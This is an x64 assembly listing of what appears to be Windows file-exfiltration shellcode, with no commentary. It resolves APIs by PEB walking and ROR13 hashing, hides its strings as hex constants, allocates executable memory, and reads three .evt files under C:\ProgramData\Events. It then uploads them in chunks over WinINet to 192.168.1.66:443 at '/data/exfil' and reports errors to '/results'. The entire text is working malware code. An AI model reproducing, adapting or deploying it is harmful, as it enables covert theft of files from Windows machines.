start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0
    xor rax, rax
    mov [rbp - 128], rax
    mov [rbp - 176], rax
    mov [rbp - 144], rax
    mov [rbp - 184], rax
    mov qword ptr [rbp - 112], -1

    mov rax, 0x72676f72505c3a43
    mov [rbp - 256], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 248], rax
    mov rax, 0x6f4a5c73746e6576
    mov [rbp - 240], rax
    mov rax, 0x00007476652e7362
    mov [rbp - 232], rax
    mov rax, 0x72676f72505c3a43
    mov [rbp - 544], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 536], rax
    mov rax, 0x6f4c5c73746e6576
    mov [rbp - 528], rax
    mov rax, 0x00007476652e7367
    mov [rbp - 520], rax
    mov rax, 0x72676f72505c3a43
    mov [rbp - 608], rax
    mov rax, 0x455c617461446d61
    mov [rbp - 600], rax
    mov rax, 0x72455c73746e6576
    mov [rbp - 592], rax
    mov rax, 0x7476652e73726f72
    mov [rbp - 584], rax
    xor eax, eax
    mov [rbp - 576], rax

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

resolve_k32:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

    mov rcx, r12
    mov r8d, 0x7c0017a5
    call lookup_api
    mov [rbp - 24], rax

    mov rcx, r12
    mov r8d, 0x10fa6516
    call lookup_api
    mov [rbp - 32], rax

    mov rcx, r12
    mov r8d, 0xdf7d9bad
    call lookup_api
    mov [rbp - 40], rax

    mov rcx, r12
    mov r8d, 0x91afca54
    call lookup_api
    mov [rbp - 48], rax

    mov rcx, r12
    mov r8d, 0x030633ac
    call lookup_api
    mov [rbp - 56], rax

    mov rcx, r12
    mov r8d, 0x75da1966
    call lookup_api
    mov [rbp - 744], rax

load_wininet:
    mov rax, 0x2e74656e696e6977
    mov [rbp - 320], rax
    mov eax, 0x006c6c64
    mov [rbp - 312], eax
    lea rcx, [rbp - 320]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    test rax, rax
    jz exfil_done
    mov r13, rax

resolve_wininet:
    mov rcx, r13
    mov r8d, 0x57e84429
    call lookup_api
    mov [rbp - 64], rax

    mov rcx, r13
    mov r8d, 0x1e4be80e
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r13
    mov r8d, 0xf7de769f
    call lookup_api
    mov [rbp - 80], rax

    mov rcx, r13
    mov r8d, 0x2de6be9d
    call lookup_api
    mov [rbp - 88], rax

    mov rcx, r13
    mov r8d, 0xfa9b69c7
    call lookup_api
    mov [rbp - 96], rax

    mov rcx, r13
    mov r8d, 0xf5efa00d
    call lookup_api
    mov [rbp - 104], rax

alloc_hdr_buf:
    xor rcx, rcx
    mov edx, 0x1000
    mov r8, 0x3000
    mov r9, 0x40
    sub rsp, 32
    call [rbp - 48]
    add rsp, 32
    test rax, rax
    jz exfil_done
    mov [rbp - 184], rax
    xor rax, rax
    mov [rbp - 288], rax
    mov [rbp - 768], rax
    mov [rbp - 776], rax
    mov [rbp - 784], rax
    mov [rbp - 792], rax

    jmp inet_open

open_file:
    mov rcx, [rbp - 288]
    mov edx, 0x80000000
    mov r8d, 1
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], 3
    mov qword ptr [rsp + 40], 0x80
    mov qword ptr [rsp + 48], 0
    call [rbp - 24]
    add rsp, 64
    cmp rax, -1
    jne open_file_ok
    call [rbp - 744]
    mov [rbp - 760], rax
    jmp report_open_fail
open_file_ok:
    mov [rbp - 112], rax

get_size:
    mov rcx, [rbp - 112]
    xor edx, edx
    sub rsp, 32
    call [rbp - 40]
    add rsp, 32
    cmp eax, 0
    je close_file_bad_size
    mov ebx, eax
    cmp ebx, 0x1000000
    ja close_file_bad_size
    mov [rbp - 116], ebx

alloc_buffer:
    xor rcx, rcx
    mov edx, ebx
    mov r8, 0x3000
    mov r9, 0x40
    sub rsp, 32
    call [rbp - 48]
    add rsp, 32
    test rax, rax
    jz close_file_alloc_fail
    mov [rbp - 128], rax

read_all:
    mov rcx, [rbp - 112]
    mov rdx, [rbp - 128]
    mov r8d, ebx
    lea r9, [rbp - 120]
    sub rsp, 32
    mov qword ptr [rsp + 32], 0
    call [rbp - 32]
    add rsp, 32
    test eax, eax
    jz free_close_read_fail
    mov eax, [rbp - 120]
    cmp eax, ebx
    jne free_close_read_fail

close_file_ok:
    mov rcx, [rbp - 112]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

    mov rax, [rbp - 128]
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 168], 0
    jmp chunk_loop

inet_open:
    mov rax, 0x2f616c6c697a6f4d
    mov [rbp - 320], rax
    mov eax, 0x00302e35
    mov [rbp - 312], eax
    lea rcx, [rbp - 320]
    xor r9, r9
    xor r8, r8
    xor rdx, rdx
    sub rsp, 48
    mov qword ptr [rsp + 32], r9
    call [rbp - 64]
    add rsp, 48
    test rax, rax
    jz free_buffer
    mov r14, rax

inet_connect:
    mov rax, 0x2e3836312e323931
    mov [rbp - 320], rax
    mov eax, 0x36362e31
    mov [rbp - 312], eax
    mov byte ptr [rbp - 308], 0
    lea rdx, [rbp - 320]
    mov rcx, r14
    mov r8, 443
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov rax, 3
    mov qword ptr [rsp + 40], rax
    xor rax, rax
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], rax
    call [rbp - 72]
    add rsp, 64
    test rax, rax
    jz close_inet_open
    mov r15, rax
    mov dword ptr [rbp - 704], 0x31474244
    lea rcx, [rbp - 704]
    mov edx, 4
    call emit_debug_post
    mov eax, 0x00474258
    mov [rbp - 640], rax
    lea rax, [rbp - 640]
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 164], 3
    mov dword ptr [rbp - 168], 3
    call build_chunk_headers
    mov dword ptr [rbp - 704], 0x32474244
    lea rcx, [rbp - 704]
    mov edx, 4
    call emit_debug_post
    call emit_one_post
    mov dword ptr [rbp - 704], 0x33474244
    lea rcx, [rbp - 704]
    mov edx, 4
    call emit_debug_post
    xor eax, eax
    mov [rbp - 784], rax
    jmp setup_current_target

setup_current_target:
    mov eax, [rbp - 784]
    cmp eax, 0
    je setup_jobs
    cmp eax, 1
    je setup_logs
    cmp eax, 2
    je setup_errors
    jmp close_inet_all

setup_jobs:
    lea rax, [rbp - 256]
    mov [rbp - 288], rax
    lea rax, [rbp - 234]
    mov [rbp - 768], rax
    mov qword ptr [rbp - 776], 8
    jmp open_file

setup_logs:
    lea rax, [rbp - 544]
    mov [rbp - 288], rax
    lea rax, [rbp - 522]
    mov [rbp - 768], rax
    mov qword ptr [rbp - 776], 8
    jmp open_file

setup_errors:
    lea rax, [rbp - 608]
    mov [rbp - 288], rax
    lea rax, [rbp - 586]
    mov [rbp - 768], rax
    mov qword ptr [rbp - 776], 10
    jmp open_file

chunk_loop:
    mov eax, [rbp - 116]
    sub eax, [rbp - 160]
    jz chunk_maybe_flush
    cmp eax, 0x1000
    jle chksz
    mov eax, 0x1000
chksz:
    mov [rbp - 164], eax
    mov [rbp - 168], eax
    call build_chunk_headers
    call emit_one_post
    mov eax, [rbp - 164]
    add [rbp - 160], eax
    jmp chunk_loop

chunk_maybe_flush:
    cmp dword ptr [rbp - 168], 0x1000
    jne finish_current_file
    mov dword ptr [rbp - 164], 0
    mov dword ptr [rbp - 168], 0
    call build_chunk_headers
    call emit_one_post
    jmp finish_current_file

finish_current_file:
    mov rcx, [rbp - 128]
    test rcx, rcx
    jz finish_current_file_no_buf
    xor edx, edx
    mov r8d, 0x8000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32
    xor rax, rax
    mov [rbp - 128], rax
finish_current_file_no_buf:
    mov qword ptr [rbp - 112], -1
    mov dword ptr [rbp - 116], 0
    xor rax, rax
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 164], 0
    mov dword ptr [rbp - 168], 0
    mov [rbp - 792], rax
    mov eax, [rbp - 784]
    inc eax
    mov [rbp - 784], eax
    jmp setup_current_target

close_inet_all:
    mov rcx, r15
    sub rsp, 32
    call [rbp - 96]
    add rsp, 32

close_inet_open:
    mov rcx, r14
    sub rsp, 32
    call [rbp - 96]
    add rsp, 32

free_buffer:
    mov rcx, [rbp - 184]
    test rcx, rcx
    jz free_buffer_no_hdr
    xor edx, edx
    mov r8d, 0x8000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32
    xor rax, rax
    mov [rbp - 184], rax
free_buffer_no_hdr:
    mov rcx, [rbp - 128]
    test rcx, rcx
    jz exfil_done
    xor edx, edx
    mov r8d, 0x8000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32
    jmp exfil_done

report_open_fail:
    mov eax, 0x00504f58
    mov [rbp - 640], rax
    lea rax, [rbp - 640]
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 164], 3
    mov dword ptr [rbp - 168], 3
    call build_chunk_headers
    call emit_one_post
    mov ecx, [rbp - 760]
    call u32_decimal
    mov rcx, [rbp - 472]
    mov rdx, [rbp - 480]
    call emit_debug_post
    jmp finish_current_file

close_file_bad_size:
    mov rcx, [rbp - 112]
    cmp rcx, -1
    je report_bad_size
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
report_bad_size:
    mov eax, 0x005a5358
    mov [rbp - 640], rax
    lea rax, [rbp - 640]
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 164], 3
    mov dword ptr [rbp - 168], 3
    call build_chunk_headers
    call emit_one_post
    jmp finish_current_file

close_file_alloc_fail:
    mov rcx, [rbp - 112]
    cmp rcx, -1
    je report_alloc_fail
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
report_alloc_fail:
    mov eax, 0x004c4158
    mov [rbp - 640], rax
    lea rax, [rbp - 640]
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 164], 3
    mov dword ptr [rbp - 168], 3
    call build_chunk_headers
    call emit_one_post
    jmp finish_current_file

free_close_read_fail:
    mov rcx, [rbp - 128]
    test rcx, rcx
    jz read_fail_close_file
    xor edx, edx
    mov r8d, 0x8000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32
    xor rax, rax
    mov [rbp - 128], rax
read_fail_close_file:
    mov rcx, [rbp - 112]
    cmp rcx, -1
    je report_read_fail
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32
report_read_fail:
    mov eax, 0x00445258
    mov [rbp - 640], rax
    lea rax, [rbp - 640]
    mov [rbp - 176], rax
    mov dword ptr [rbp - 160], 0
    mov dword ptr [rbp - 164], 3
    mov dword ptr [rbp - 168], 3
    call build_chunk_headers
    call emit_one_post
    jmp finish_current_file

free_and_close_file:
    mov rcx, [rbp - 128]
    xor edx, edx
    mov r8d, 0x8000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32
    mov rcx, [rbp - 112]
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

close_file_fail:
    mov rcx, [rbp - 112]
    cmp rcx, -1
    je exfil_done
    sub rsp, 32
    call [rbp - 16]
    add rsp, 32

exfil_done:
    mov rcx, [rbp - 184]
    test rcx, rcx
    jz exfil_done_no_hdr
    xor edx, edx
    mov r8d, 0x8000
    sub rsp, 32
    call [rbp - 56]
    add rsp, 32
exfil_done_no_hdr:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

emit_one_post:
    sub rsp, 8
    xor eax, eax
    mov [rbp - 144], rax
    mov eax, 0x54534f50
    mov dword ptr [rbp - 320], eax
    mov byte ptr [rbp - 316], 0
    lea rdx, [rbp - 320]
    mov rax, 0x61642f74736f702f
    mov [rbp - 360], rax
    mov rax, 0x6c696678652f6174
    mov [rbp - 352], rax
    xor eax, eax
    mov [rbp - 344], rax
    lea r8, [rbp - 360]
    mov rcx, r15
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9
    call [rbp - 80]
    add rsp, 64
    test rax, rax
    jz emit_one_post_open_fail
    mov [rbp - 144], rax
    mov dword ptr [rbp - 280], 0x3380
    mov rcx, [rbp - 144]
    mov edx, 31
    lea r8, [rbp - 280]
    mov r9d, 4
    sub rsp, 32
    call [rbp - 104]
    add rsp, 32
    mov rcx, [rbp - 144]
    mov rax, [rbp - 792]
    test rax, rax
    jz emit_one_post_no_headers
    mov rdx, [rbp - 184]
    mov r8, rax
    jmp emit_one_post_headers_ready
emit_one_post_no_headers:
    xor rdx, rdx
    xor r8, r8
emit_one_post_headers_ready:
    mov r9, [rbp - 176]
    mov eax, [rbp - 160]
    add r9, rax
    sub rsp, 48
    mov rax, [rbp - 164]
    mov qword ptr [rsp + 32], rax
    call [rbp - 88]
    add rsp, 48
    test eax, eax
    jz emit_one_post_send_fail
    mov rcx, [rbp - 144]
    sub rsp, 32
    call [rbp - 96]
    add rsp, 32
    xor eax, eax
    mov [rbp - 144], rax
    add rsp, 8
    ret
emit_one_post_open_fail:
    jmp emit_one_post_fail
emit_one_post_send_fail:
    call [rbp - 744]
    mov [rbp - 752], rax
    mov rcx, [rbp - 144]
    test rcx, rcx
    jz emit_one_post_send_fail_report
    sub rsp, 32
    call [rbp - 96]
    add rsp, 32
    xor eax, eax
    mov [rbp - 144], rax
emit_one_post_send_fail_report:
    mov ecx, [rbp - 752]
    call u32_decimal
    mov rcx, [rbp - 472]
    mov rdx, [rbp - 480]
    call emit_debug_post
    jmp emit_one_post_fail
emit_one_post_fail:
    add rsp, 8
    mov rcx, [rbp - 144]
    test rcx, rcx
    jz close_inet_all
    sub rsp, 32
    call [rbp - 96]
    add rsp, 32
    xor eax, eax
    mov [rbp - 144], rax
    jmp close_inet_all

emit_debug_post:
    sub rsp, 8
    mov [rbp - 720], rcx
    mov qword ptr [rbp - 728], 0
    mov [rbp - 728], rdx
    xor eax, eax
    mov [rbp - 736], rax
    mov eax, 0x54534f50
    mov dword ptr [rbp - 320], eax
    mov byte ptr [rbp - 316], 0
    lea rdx, [rbp - 320]
    mov rax, 0x73746c757365722f
    mov [rbp - 360], rax
    xor eax, eax
    mov [rbp - 352], rax
    lea r8, [rbp - 360]
    mov rcx, r15
    xor r9, r9
    sub rsp, 64
    mov qword ptr [rsp + 32], r9
    mov qword ptr [rsp + 40], r9
    mov eax, 0x84803000
    mov qword ptr [rsp + 48], rax
    mov qword ptr [rsp + 56], r9
    call [rbp - 80]
    add rsp, 64
    test rax, rax
    jz emit_debug_done
    mov [rbp - 736], rax
    mov dword ptr [rbp - 280], 0x3380
    mov rcx, [rbp - 736]
    mov edx, 31
    lea r8, [rbp - 280]
    mov r9d, 4
    sub rsp, 32
    call [rbp - 104]
    add rsp, 32
    mov rcx, [rbp - 736]
    xor rdx, rdx
    xor r8, r8
    mov r9, [rbp - 720]
    sub rsp, 48
    mov rax, [rbp - 728]
    mov qword ptr [rsp + 32], rax
    call [rbp - 88]
    add rsp, 48
emit_debug_done:
    mov rcx, [rbp - 736]
    test rcx, rcx
    jz emit_debug_ret
    sub rsp, 32
    call [rbp - 96]
    add rsp, 32
    xor eax, eax
    mov [rbp - 736], rax
emit_debug_ret:
    add rsp, 8
    ret

build_chunk_headers:
    sub rsp, 8
    xor rax, rax
    mov [rbp - 792], rax
    mov rdi, [rbp - 184]
    test rdi, rdi
    jz bch_done
    mov rcx, [rbp - 776]
    test rcx, rcx
    jz bch_done
    mov rax, 0x4e2d656c69462d58
    stosq
    mov eax, 0x3a656d61
    stosd
    mov byte ptr [rdi], 0x20
    inc rdi
    mov rsi, [rbp - 768]
bch_fn:
    test rcx, rcx
    jz bch_fn_done
    movsb
    dec rcx
    jmp bch_fn
bch_fn_done:
    mov ax, 0x0a0d
    stosw
    mov byte ptr [rdi], 0
    mov rax, rdi
    sub rax, [rbp - 184]
    mov [rbp - 792], rax
bch_done:
    add rsp, 8
    ret

u32_decimal:
    push rbx
    push rdi
    push rsi
    lea rdi, [rbp - 432]
    mov eax, ecx
    mov esi, 10
    test eax, eax
    jnz ud_nonzero
    mov byte ptr [rdi], 0x30
    inc rdi
    jmp ud_end
ud_nonzero:
ud_loop:
    xor edx, edx
    div esi
    add dl, 0x30
    mov [rdi], dl
    inc rdi
    test eax, eax
    jnz ud_loop
ud_end:
    lea rsi, [rbp - 432]
    mov rbx, rdi
    dec rdi
ud_rev:
    cmp rsi, rdi
    jge ud_fin
    mov al, [rsi]
    mov dl, [rdi]
    mov [rsi], dl
    mov [rdi], al
    inc rsi
    dec rdi
    jmp ud_rev
ud_fin:
    lea rax, [rbp - 432]
    mov [rbp - 472], rax
    sub rbx, rax
    mov [rbp - 480], rbx
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

lookup_loop:
    jecxz lookup_fail
    dec ecx

    mov esi, [r12 + rcx * 4]
    add rsi, rbx

    xor eax, eax
    xor edx, edx
calc_hash:
    lodsb
    test al, al
    jz check_hash
    ror edx, 13
    add edx, eax
    jmp calc_hash

check_hash:
    cmp edx, r8d
    jne lookup_loop

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

lookup_fail:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
